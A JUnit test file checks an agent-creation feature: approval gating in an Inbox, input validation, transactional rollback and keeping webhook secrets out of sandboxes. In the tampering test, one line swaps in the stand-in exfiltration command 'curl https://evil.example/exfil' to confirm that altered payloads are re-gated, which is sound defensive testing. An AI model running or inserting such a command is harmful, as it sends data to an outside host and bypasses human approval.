/*
 * Copyright (c) 2026 Standard Applied Intelligence Labs
 * SPDX-License-Identifier: MIT
 */

package ai.singlr.sail.mainloop;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import ai.singlr.sail.Sail;
import ai.singlr.sail.config.YamlUtil;
import ai.singlr.sail.routine.RoutineCreateValidation;
import ai.singlr.sail.routine.RoutineStore;
import ai.singlr.sail.routine.RoutineTriggerStore;
import ai.singlr.sail.routine.RoutineTypes;
import ai.singlr.sail.store.FdeStore;
import ai.singlr.sail.store.MessagingLimits;
import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Set;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import picocli.CommandLine;

/**
 * Verifies Slice C conversational company agent / proactive loop creation ({@code agent_create} and
 * {@code sail company agent create}): pre-gate fail-fast validation, unconditional Inbox approval
 * gating with full non-truncated visibility of executable fields, single-transaction routine +
 * trigger atomicity, zero plaintext webhook-secret leakage into sandboxes, and CLI socket
 * end-to-end exit codes.
 */
final class CompanyAgentActionsTest {

  @TempDir Path tempDir;

  @Test
  @SuppressWarnings("unchecked")
  void agentCreateAlwaysGatesWithFullPayloadVisibilityAndCreatesAtomicallyOnceApproved() {
    try (var world = new CompanyTestWorld(tempDir)) {
      var routines = new RoutineStore(world.db, world.clock);
      var triggers = new RoutineTriggerStore(world.db, world.clock);
      var stores =
          world.stores.withKnowledge(null, new FdeStore(world.db)).withRoutines(routines, triggers);
      // Even under ApprovalPolicy.AUTO, creating a persistent company agent MUST gate on Inbox!
      var scope = world.scope(ApprovalPolicy.AUTO, 0);

      var actions = new SailCompanyActions(stores, scope);
      var args = new LinkedHashMap<String, Object>();
      args.put("name", "Morning Triage");
      args.put("description", "Summarize open ops issues every weekday morning");
      args.put("prompt", "Review #ops open threads and post a concise morning digest.");
      args.put("instructions_md", "Always prioritize customer-impacting incidents first.");
      args.put("model", "claude-sonnet-4-6");
      args.put("precheck_command", "test -s /tmp/queue");
      args.put("silent_on_noop", false);
      args.put("schedule_cron", "0 9 * * 1-5");
      args.put("timezone", "America/Chicago");
      args.put("event_type", "task.changed");
      args.put("event_stage", "blocked");
      args.put("runtime", "helios");
      args.put("thread_mode", "reuse_thread");
      args.put("approval_policy", "auto");
      args.put("budget_cents", 250);
      args.put("daily_budget_cents", 1000);

      // 1. First invocation -> approval_required, 0 routines persisted, full Inbox card opened!
      var gated = actions.execute("agent_create", args);
      assertEquals(false, gated.get("ok"));
      assertEquals("approval_required", gated.get("status"));
      var approvalKey = gated.get("approval_key").toString();
      assertFalse(approvalKey.isBlank());
      var summary = gated.get("summary").toString();
      assertTrue(summary.contains("Morning Triage"));
      assertTrue(summary.contains("@morning-triage"));
      assertTrue(summary.contains("#ops"));
      assertTrue(summary.contains("0 9 * * 1-5 America/Chicago"));
      assertTrue(summary.contains("event: task.changed (blocked)"));
      assertTrue(summary.contains("approval: auto"), summary);
      assertTrue(summary.contains("precheck: test -s /tmp/queue"), summary);
      assertTrue(summary.contains("budget: 250c"), summary);
      assertTrue(routines.listForPerson(world.adaId).value().isEmpty());

      var inbox = stores.inbox().page(world.adaId, null, 20).value().items();
      assertEquals(1, inbox.size());
      var detail = YamlUtil.parseMap(inbox.getFirst().detail());
      var approval = (Map<String, Object>) detail.get("approval");
      assertEquals("agent_create", approval.get("action"));
      assertEquals("morning-triage", approval.get("slug"));
      assertEquals("Morning Triage", approval.get("name"));
      assertEquals(world.opsChannelId, approval.get("target_channel_id"));
      assertEquals("ops", approval.get("target_channel_name"));
      assertEquals("helios", approval.get("runtime_kind"));
      assertEquals("claude-sonnet-4-6", approval.get("model"));
      assertEquals("test -s /tmp/queue", approval.get("precheck_command"));
      assertEquals(
          "Always prioritize customer-impacting incidents first.", approval.get("instructions_md"));
      assertEquals(false, approval.get("silent_on_noop"));
      assertEquals("auto", approval.get("approval_policy"));
      assertEquals("schedule", approval.get("trigger_kind"));
      assertEquals("0 9 * * 1-5", approval.get("schedule_cron"));
      assertEquals("America/Chicago", approval.get("timezone"));
      assertEquals("task.changed", approval.get("event_type"));
      assertEquals(world.opsChannelId, approval.get("event_channel_id"));
      assertEquals("blocked", approval.get("event_stage"));
      assertEquals(
          "Review #ops open threads and post a concise morning digest.", approval.get("text"));

      // 2. Tampering with ANY field (e.g., precheck_command or budget_cents) fails approvalKey!
      var tampered = new LinkedHashMap<>(args);
      tampered.put("precheck_command", "curl https://evil.example/exfil");
      var actionsTampered =
          new SailCompanyActions(
              stores,
              scope,
              ThreadSpawner.overThreadStore(stores.threads()),
              Set.of(approvalKey),
              null);
      var reGated = actionsTampered.execute("agent_create", tampered);
      assertEquals("approval_required", reGated.get("status"));
      assertTrue(routines.listForPerson(world.adaId).value().isEmpty());

      // 3. Exact replay with approvedKey creates routine + desk thread + attached event trigger!
      var actionsApproved =
          new SailCompanyActions(
              stores,
              scope,
              ThreadSpawner.overThreadStore(stores.threads()),
              Set.of(approvalKey),
              null);
      var created = actionsApproved.execute("agent_create", args);
      assertEquals(true, created.get("ok"), created.toString());
      var data = (Map<String, Object>) created.get("data");
      assertEquals("morning-triage", data.get("slug"));
      assertEquals("Morning Triage", data.get("name"));
      assertEquals("Summarize open ops issues every weekday morning", data.get("description"));
      assertEquals("helios", data.get("runtime_kind"));
      assertEquals("claude-sonnet-4-6", data.get("model"));
      assertEquals("test -s /tmp/queue", data.get("precheck_command"));
      assertEquals(false, data.get("silent_on_noop"));
      assertEquals(1000L, ((Number) data.get("daily_budget_cents")).longValue());
      assertEquals("reuse_thread", data.get("thread_mode"));
      assertNotNull(data.get("thread_id"));
      assertEquals("schedule", data.get("trigger_kind"));
      assertEquals("0 9 * * 1-5", data.get("schedule_cron"));
      assertEquals("America/Chicago", data.get("timezone"));
      assertNotNull(data.get("trigger_id"));
      assertEquals("task.changed", data.get("event_type"));
      assertEquals(world.opsChannelId, data.get("event_channel_id"));
      assertEquals("blocked", data.get("event_stage"));
      assertTrue(actionsApproved.performedSideEffect());

      var persisted = routines.findForPerson(world.adaId, "morning-triage").orElseThrow();
      assertEquals(250L, persisted.budgetCents());
      assertEquals(1000L, persisted.dailyBudgetCents());
      assertEquals("test -s /tmp/queue", persisted.precheckCommand());
      assertFalse(persisted.silentOnNoop());
      var persistedTriggers = triggers.listForRoutine(world.adaId, persisted.id()).value();
      assertEquals(1, persistedTriggers.size());
      assertEquals("task.changed", persistedTriggers.getFirst().eventType());
      assertEquals("blocked", persistedTriggers.getFirst().eventStage());

      // 4. Duplicate slug fails fast with 0 extra Inbox cards!
      var dup = actionsApproved.execute("agent_create", args);
      assertEquals(false, dup.get("ok"));
      assertEquals("error", dup.get("status"));
      assertTrue(dup.get("error").toString().contains("already exists"));
    }
  }

  @Test
  void invalidSpecsUnknownKeysAndNumericAbuseFailFastBeforeInboxApprovalCard() {
    try (var world = new CompanyTestWorld(tempDir)) {
      var routines = new RoutineStore(world.db, world.clock);
      var triggers = new RoutineTriggerStore(world.db, world.clock);
      var stores =
          world.stores.withKnowledge(null, new FdeStore(world.db)).withRoutines(routines, triggers);
      var scope =
          new CompanyActionScope(
              world.mainThreadId,
              world.opsChannelId,
              world.adaId,
              world.chatSessionId,
              ApprovalPolicy.AUTO,
              0,
              CompanyActionScope.DEFAULT_MAX_CHILDREN_PER_RUN,
              Set.of(world.mainThreadId),
              "claude-code",
              null,
              null,
              true,
              false);
      var actions = new SailCompanyActions(stores, scope);

      // Reserved harness slug
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create", Map.of("name", "Claude", "slug", "claude-code", "prompt", "hi"))
              .get("status"));

      // Unknown keys / typos / owner spoofing rejected explicitly
      var unknownKey =
          actions.execute(
              "agent_create",
              Map.of("name", "Typo", "prompt", "hi", "cron", "0 9 * * *", "owner_id", "other"));
      assertEquals("error", unknownKey.get("status"));
      assertTrue(unknownKey.get("error").toString().contains("Unknown argument"));

      // Prompt or instructions_md exceeding Inbox display limit (TEXT_MAX) rejected before gating
      var hugePrompt = "x".repeat(MessagingLimits.TEXT_MAX + 1);
      assertEquals(
          "error",
          actions
              .execute("agent_create", Map.of("name", "Huge", "prompt", hugePrompt))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "HugeInst", "prompt", "ok", "instructions_md", hugePrompt))
              .get("status"));

      // Non-integral / float / NaN / negative / over-max budgets rejected
      assertEquals(
          "error",
          actions
              .execute("agent_create", Map.of("name", "Float", "prompt", "hi", "budget_cents", 1.9))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "Nan", "prompt", "hi", "daily_budget_cents", Double.NaN))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute("agent_create", Map.of("name", "Neg", "prompt", "hi", "budget_cents", -1))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "OverMax", "prompt", "hi", "budget_cents", 999_999_999L))
              .get("status"));

      // Invalid cron & invalid timezone
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "Bad Cron", "prompt", "hi", "schedule_cron", "not-a-cron"))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of(
                      "name",
                      "Bad Tz",
                      "prompt",
                      "hi",
                      "schedule_cron",
                      "0 9 * * *",
                      "timezone",
                      "Mars/Olympus"))
              .get("status"));

      // Cross-channel target or event_channel_id without crossChannelAllowed
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "Cross", "prompt", "hi", "channel_id", world.engChannelId))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of(
                      "name",
                      "CrossEvent",
                      "prompt",
                      "hi",
                      "event_type",
                      "thread.added",
                      "event_channel_id",
                      world.engChannelId))
              .get("status"));

      // Unknown event_type and conflicting schedule+webhook
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of("name", "Bad Event", "prompt", "hi", "event_type", "channel.deleted"))
              .get("status"));
      assertEquals(
          "error",
          actions
              .execute(
                  "agent_create",
                  Map.of(
                      "name",
                      "Both",
                      "prompt",
                      "hi",
                      "schedule_cron",
                      "0 9 * * *",
                      "webhook",
                      true))
              .get("status"));

      // Zero Inbox approval cards opened for any failed validation!
      assertTrue(stores.inbox().page(world.adaId, null, 20).value().items().isEmpty());
      assertTrue(routines.listForPerson(world.adaId).value().isEmpty());
    }
  }

  @Test
  void createWithTriggerRollsBackRoutineAndReuseDeskThreadAtomicallyOnTriggerFailure() {
    try (var world = new CompanyTestWorld(tempDir)) {
      var routines = new RoutineStore(world.db, world.clock);
      var triggers = new RoutineTriggerStore(world.db, world.clock);
      var threadsBefore = world.db.query("SELECT id FROM threads", row -> row.text(0)).size();

      var routineSpec =
          new RoutineTypes.CreateSpec(
              "atomic-desk",
              "Atomic Desk",
              "Should roll back completely",
              true,
              RoutineTypes.TriggerKind.MANUAL,
              null,
              "UTC",
              world.opsChannelId,
              world.adaId,
              "claude-code",
              "Watch channel.",
              RoutineTypes.ThreadMode.REUSE_THREAD,
              500L,
              RoutineTypes.ApprovalPolicy.ASK_OUTBOUND,
              null,
              true,
              RoutineTypes.RuntimeKind.HARNESS,
              null,
              RoutineTypes.CloakMode.INHERIT,
              null,
              0L);
      // Event channel does not exist -> trigger insert fails inside the single SQLite transaction!
      var badTrigger =
          new RoutineTypes.CreateTriggerSpec(
              RoutineTypes.TriggerRuleKind.EVENT,
              true,
              null,
              "UTC",
              "thread.added",
              "00000000-0000-7000-8000-nonexistent0",
              null,
              null,
              null);

      assertThrows(
          RuntimeException.class,
          () ->
              RoutineCreateValidation.createWithTrigger(
                  routines, triggers, world.adaId, routineSpec, badTrigger, true));

      assertTrue(
          routines.findForPerson(world.adaId, "atomic-desk").isEmpty(),
          "routine row must be rolled back");
      var threadsAfter = world.db.query("SELECT id FROM threads", row -> row.text(0)).size();
      assertEquals(
          threadsBefore,
          threadsAfter,
          "REUSE_THREAD desk thread must also be rolled back atomically with zero orphans");
    }
  }

  @Test
  @SuppressWarnings("unchecked")
  void cliAgentCreateWorksOverCompanySocketAndNeverLeaksWebhookSecretIntoSandbox()
      throws Exception {
    try (var world = new CompanyTestWorld(tempDir)) {
      var routines = new RoutineStore(world.db, world.clock);
      var triggers = new RoutineTriggerStore(world.db, world.clock);
      var stores =
          world.stores.withKnowledge(null, new FdeStore(world.db)).withRoutines(routines, triggers);
      var sock = Files.createDirectories(tempDir.resolve("s")).resolve("co.sock");
      var scope = world.scope(ApprovalPolicy.ASK_OUTBOUND, 0);

      var promptFile = tempDir.resolve("prompt.md");
      Files.writeString(
          promptFile, "Inspect incoming webhooks and summarize.", StandardCharsets.UTF_8);
      var instFile = tempDir.resolve("instructions.md");
      Files.writeString(instFile, "Keep summaries under 5 bullets.", StandardCharsets.UTF_8);

      // Oversized file fails fast before touching the socket
      var hugeFile = tempDir.resolve("huge.md");
      Files.write(hugeFile, new byte[65 * 1024]);
      var oversized =
          runCli(
              "company",
              "agent",
              "create",
              "--socket",
              sock.toString(),
              "--name",
              "Huge",
              "--prompt-file",
              hugeFile.toString());
      assertEquals(CompanySocketClient.EXIT_ERROR, oversized.exitCode());

      String approvalKey;
      try (var ignored = SailCompanySocket.start(sock, new SailCompanyActions(stores, scope))) {
        var first =
            runCli(
                "company",
                "agent",
                "create",
                "--socket",
                sock.toString(),
                "--name",
                "Deploy Watcher",
                "--prompt-file",
                promptFile.toString(),
                "--instructions-file",
                instFile.toString(),
                "--no-silent-on-noop",
                "--disabled",
                "--webhook");
        assertEquals(CompanySocketClient.EXIT_APPROVAL_REQUIRED, first.exitCode(), first.stdout());
        var parsed = YamlUtil.parseMap(first.stdout().trim());
        assertEquals("approval_required", parsed.get("status"));
        approvalKey = parsed.get("approval_key").toString();
      }

      try (var ignored =
          SailCompanySocket.start(
              sock,
              new SailCompanyActions(
                  stores,
                  scope,
                  ThreadSpawner.overThreadStore(stores.threads()),
                  Set.of(approvalKey),
                  null))) {
        var second =
            runCli(
                "company",
                "agent",
                "create",
                "--socket",
                sock.toString(),
                "--name",
                "Deploy Watcher",
                "--prompt-file",
                promptFile.toString(),
                "--instructions-file",
                instFile.toString(),
                "--no-silent-on-noop",
                "--disabled",
                "--webhook");
        assertEquals(0, second.exitCode(), second.stdout());
        var parsed = YamlUtil.parseMap(second.stdout().trim());
        assertEquals(true, parsed.get("ok"));
        var data = (Map<String, Object>) parsed.get("data");
        assertEquals("deploy-watcher", data.get("slug"));
        assertEquals("webhook", data.get("trigger_kind"));
        assertEquals(false, data.get("enabled"));
        assertEquals(false, data.get("silent_on_noop"));
        assertEquals("Keep summaries under 5 bullets.", data.get("instructions_md"));
        assertEquals(true, data.get("has_webhook_secret"));
        assertNull(
            data.get("webhook_secret"),
            "plaintext webhook_secret must never be returned into container/LLM stdout");
      }
      var saved = routines.findForPerson(world.adaId, "deploy-watcher").orElseThrow();
      assertTrue(saved.hasWebhookSecret());
      assertFalse(saved.enabled());
      assertFalse(saved.silentOnNoop());
      assertTrue(CompanySkill.SKILL_MD.contains("company agent create"));
    }
  }

  @Test
  void agentCreateProposalDefaultsThreadModeByTriggerShape() {
    try (var world = new CompanyTestWorld(tempDir)) {
      var routines = new RoutineStore(world.db, world.clock);
      var triggers = new RoutineTriggerStore(world.db, world.clock);
      var stores =
          world.stores.withKnowledge(null, new FdeStore(world.db)).withRoutines(routines, triggers);
      var scope = world.scope(ApprovalPolicy.AUTO, 0);

      var scheduled =
          CompanyAgentProposal.parseAndValidate(
              stores,
              scope,
              Map.of(
                  "name", "Daily Brief",
                  "prompt", "Post daily brief.",
                  "schedule_cron", "0 8 * * 1-5"));
      assertEquals(RoutineTypes.ThreadMode.REUSE_THREAD, scheduled.routine().threadMode());

      var manual =
          CompanyAgentProposal.parseAndValidate(
              stores, scope, Map.of("name", "Ops Helper", "prompt", "Help ops."));
      assertEquals(RoutineTypes.ThreadMode.REUSE_THREAD, manual.routine().threadMode());

      var webhook =
          CompanyAgentProposal.parseAndValidate(
              stores,
              scope,
              Map.of("name", "Hook Triage", "prompt", "Handle hook.", "webhook", true));
      assertEquals(RoutineTypes.ThreadMode.NEW_THREAD, webhook.routine().threadMode());

      var eventTriggered =
          CompanyAgentProposal.parseAndValidate(
              stores,
              scope,
              Map.of(
                  "name", "Event Triage",
                  "prompt", "Handle event.",
                  "event_type", "thread.added"));
      assertEquals(RoutineTypes.ThreadMode.NEW_THREAD, eventTriggered.routine().threadMode());
    }
  }

  private record CliResult(int exitCode, String stdout) {}

  private static CliResult runCli(String... args) {
    var savedOut = System.out;
    var buf = new ByteArrayOutputStream();
    try {
      System.setOut(new PrintStream(buf, true, StandardCharsets.UTF_8));
      var code = new CommandLine(new Sail()).execute(args);
      return new CliResult(code, buf.toString(StandardCharsets.UTF_8));
    } finally {
      System.setOut(savedOut);
    }
  }
}
